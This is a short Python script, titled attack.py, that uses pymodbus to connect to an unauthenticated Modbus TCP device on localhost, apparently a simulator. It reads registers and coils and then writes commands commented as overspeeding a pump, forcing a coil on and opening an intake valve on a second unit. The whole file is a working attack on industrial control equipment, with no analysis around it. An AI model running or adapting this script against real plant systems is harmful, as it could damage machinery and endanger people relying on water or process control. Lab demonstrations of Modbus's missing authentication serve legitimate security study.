#!/usr/bin/env python3
"""attack.py - read/write a Modbus device with NO credential. pymodbus 3.6.9."""
from pymodbus.client import ModbusTcpClient
c = ModbusTcpClient("127.0.0.1", port=5020); c.connect()
U = 1                                                  # unit id (slave=)
print("HR 0..9        :", c.read_holding_registers(0, count=10, slave=U).registers)
c.write_register(0, 3000, slave=U)                     # overspeed the pump
print("HR 0..9  (set) :", c.read_holding_registers(0, count=10, slave=U).registers)
print("coils 0..7     :", c.read_coils(0, count=8, slave=U).bits[:8])
c.write_coil(1, True, slave=U)                         # force a coil ON
print("coils 0..7(set):", c.read_coils(0, count=8, slave=U).bits[:8])
print("unit2 intake   :", c.read_coils(0, count=4, slave=2).bits[:4])
c.write_coil(0, True, slave=2)                         # OPEN the intake valve
print("unit2 intake(!):", c.read_coils(0, count=4, slave=2).bits[:4])
c.close()
